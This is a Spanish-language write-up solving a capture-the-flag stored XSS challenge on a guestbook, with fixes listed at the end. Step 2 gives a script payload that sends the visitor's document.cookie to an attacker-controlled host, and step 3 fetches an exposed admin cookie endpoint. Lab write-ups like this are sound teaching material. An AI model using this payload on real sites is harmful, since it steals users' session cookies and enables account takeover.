# Solución: XSS: GuestBook Exploit

## Vulnerabilidad

Cross-site scripting almacenado (CWE-79). El libro de visitas guarda cada mensaje y lo inserta en la
página sin escapar el HTML. Un `<script>` en un mensaje se ejecuta en el navegador de todos los que
abren la página, incluido el bot administrador, cuya cookie de sesión contiene la flag. Además, el reto
deja expuesta esa cookie en `/admin/cookie-jar` (exposición de información, CWE-200).

## Herramientas

Navegador, `curl` y, para el robo real, un servidor que reciba peticiones (por ejemplo,
`python3 -m http.server` en tu máquina de la VPN).

## Pasos

1. Comprueba la inyección: publica `<b>prueba</b>` y verás el texto en negrita; publica
   `<script>alert(1)</script>` y se ejecuta al cargar la página.
2. El ataque clásico envía la cookie del visitante a un servidor tuyo:

   ```html
   <script>new Image().src='http://<TU_IP>:8000/?c='+encodeURIComponent(document.cookie)</script>
   ```

   Cuando el bot revisa los mensajes, tu servidor recibe su cookie `session=ADMIN_TOKEN_...`.
3. En este laboratorio el atajo también funciona: la propia página enlaza el endpoint que muestra la
   cookie del administrador.

   ```bash
   curl http://<IP>/admin/cookie-jar
   ```

   La flag es la parte de la cookie que sigue a `ADMIN_TOKEN_`.

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Escapar toda salida HTML (`html.escape`), añadir una Content-Security-Policy que bloquee scripts en
línea, marcar las cookies de sesión como `HttpOnly` (así `document.cookie` no las lee) y no exponer
nunca credenciales en un endpoint.
